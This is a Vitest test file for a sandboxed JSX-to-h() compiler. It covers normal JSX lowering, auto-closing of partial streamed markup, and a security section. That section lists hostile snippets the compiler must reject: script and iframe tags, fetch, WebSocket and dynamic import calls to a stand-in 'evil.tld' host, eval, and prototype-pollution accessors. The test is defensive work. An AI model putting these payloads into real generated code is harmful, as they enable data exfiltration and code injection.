import { describe, expect, it } from 'vitest';
import { autoCloseJsx, compileUiJsx } from './jsxToH';

describe('compileUiJsx core JSX lowering', () => {
  it('compiles bare JSX roots, self-closing tags, fragments, props, and comments', () => {
    const res = compileUiJsx(`
      <Stack gap="md">
        {/* KPI summary */}
        <Metric label="Revenue" value={12500} positive />
        <>
          <Callout tone="info">Total &amp; net</Callout>
        </>
      </Stack>
    `);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.autoClosed).toBe(false);
    expect(res.code).toContain('h("Stack"');
    expect(res.code).toContain('h("Metric"');
    expect(res.code).toContain('"positive": true');
    expect(res.code).toContain('h(Fragment, null');
    expect(res.code).toContain('"Total & net"');
    expect(res.code).not.toContain('KPI summary');
  });

  it('compiles export default function, arrow components, nested JSX in ternaries/.map(), and comparisons', () => {
    const res = compileUiJsx(`
      const ITEMS = [{ k: "a", v: 10 }, { k: "b", v: 25 }];
      export default function BudgetCard() {
        const [limit, setLimit] = useState(15);
        const filtered = ITEMS.filter((x) => x.v < limit || x.v > 20);
        const ratio = limit / 2;
        return (
          <Stack gap="sm">
            <Slider min={0} max={50} value={limit} onChange={(v) => setLimit(v)} />
            {filtered.length > 0 ? (
              <Grid cols={2}>
                {filtered.map((item) => (
                  <Metric key={item.k} label={\`Item \${item.k}\`} value={item.v + ratio} />
                ))}
              </Grid>
            ) : (
              <Callout tone="warn">Empty</Callout>
            )}
          </Stack>
        );
      }
    `);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.code).toContain('function BudgetCard()');
    expect(res.code).toContain('const __ui_default__ = BudgetCard;');
    expect(res.code).toContain('x.v < limit || x.v > 20');
    expect(res.code).toContain('limit / 2');
    expect(res.code).toContain('h("Grid"');
    expect(res.code).toContain('h("Metric"');
    expect(res.code).toContain('h("Callout"');
  });

  it('supports export default arrow and spread props', () => {
    const res = compileUiJsx(`
      export default () => {
        const shared = { gap: "sm" };
        return <Stack {...shared}><Progress value={60} /></Stack>;
      };
    `);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.code).toContain('const __ui_default__ =');
    expect(res.code).toContain('...(shared)');
    expect(res.code).toContain('h("Progress"');
  });
});

describe('compileUiJsx streaming auto-closer', () => {
  it('auto-closes unclosed tags, open string attributes, and partial closing tags', () => {
    const cases = [
      '<Stack gap="md"><Metric label="Revenue" value="$12k"',
      '<Stack><Metric label="Rev',
      '<Stack><Grid cols={2}><Metric label="A" value={1} />',
      '<Stack><Callout title="Status">Streaming text',
      '<Stack><Metric label="A" value={1} /></St',
      'export default function App() { const [n, setN] = useState(3); return (<Stack><Metric label="N" value={n} />',
    ];

    for (const chunk of cases) {
      const closed = autoCloseJsx(chunk);
      expect(closed.autoClosed).toBe(true);
      const compiled = compileUiJsx(chunk);
      expect(compiled.ok).toBe(true);
      if (compiled.ok) {
        expect(compiled.autoClosed).toBe(true);
      }
    }
  });
});

describe('compileUiJsx static security rejections', () => {
  it('statically rejects raw lowercase HTML tags and unknown tags', () => {
    for (const src of [
      '<div>hello</div>',
      '<Stack><span>nested</span></Stack>',
      '<Stack><script>alert(1)</script></Stack>',
      '<Stack><iframe src="https://evil.tld" /></Stack>',
      '<Stack><img src="https://evil.tld/x.png" /></Stack>',
      '<Stack><UnknownEvil /></Stack>',
    ]) {
      const res = compileUiJsx(src);
      expect(res.ok).toBe(false);
      if (!res.ok) expect(res.code).toBe('DISALLOWED_TAG');
    }
  });

  it('statically rejects forbidden props (dangerouslySetInnerHTML, style=, className=, data-*, string on*, id on normal primitives)', () => {
    for (const src of [
      '<Callout dangerouslySetInnerHTML={{ __html: "<b>x</b>" }} />',
      '<Stack style={{ background: "url(https://evil.tld)" }} />',
      '<Stack className="fixed inset-0 z-[99999]" />',
      '<Stack class="evil" />',
      '<Stack id="bad" />',
      '<Stack data-secret="1" />',
      '<ActionBar onClick="alert(1)" />',
    ]) {
      const res = compileUiJsx(src);
      expect(res.ok).toBe(false);
      if (!res.ok) expect(['FORBIDDEN_PROP', 'FORBIDDEN_IDENTIFIER']).toContain(res.code);
    }

    // Media hydration primitives permit `id` in JSX so validateVNodeTree() normalizes it to `nodeId`.
    expect(compileUiJsx('<ArtifactImage id="a1" />').ok).toBe(true);
    expect(compileUiJsx('<FilePreview id="f1" />').ok).toBe(true);
  });

  it('statically rejects banned globals, dynamic import(, and prototype accessors', () => {
    const bannedSnippets = [
      'export default () => { eval("1+1"); return <Stack />; };',
      'export default () => { const f = Function("return 1"); return <Stack />; };',
      'export default () => { fetch("https://evil.tld"); return <Stack />; };',
      'export default () => { new XMLHttpRequest(); return <Stack />; };',
      'export default () => { new WebSocket("wss://evil.tld"); return <Stack />; };',
      'export default () => { importScripts("evil.js"); return <Stack />; };',
      'export default () => { import("https://evil.tld/mod.js"); return <Stack />; };',
      'export default () => { const a = {}; a.__proto__.isAdmin = true; return <Stack />; };',
      'export default () => { const a = ({}).constructor; return <Stack />; };',
      'export default () => { const a = Object.prototype; return <Stack />; };',
      'export default () => { const a = ({})["__proto__"]; return <Stack />; };',
      'export default () => { const a = ({})["constructor"]; return <Stack />; };',
    ];

    for (const src of bannedSnippets) {
      const res = compileUiJsx(src);
      expect(res.ok).toBe(false);
      if (!res.ok) {
        expect(['FORBIDDEN_IDENTIFIER', 'FORBIDDEN_SYNTAX']).toContain(res.code);
      }
    }
  });

  it('compiles large pathological inputs in linear time (no ReDoS)', () => {
    const bigText = 'a'.repeat(40_000);
    const start = performance.now();
    const res = compileUiJsx(`<Stack><Callout>${bigText}</Callout></Stack>`);
    const elapsed = performance.now() - start;
    expect(res.ok).toBe(true);
    expect(elapsed).toBeLessThan(200);
  });
});
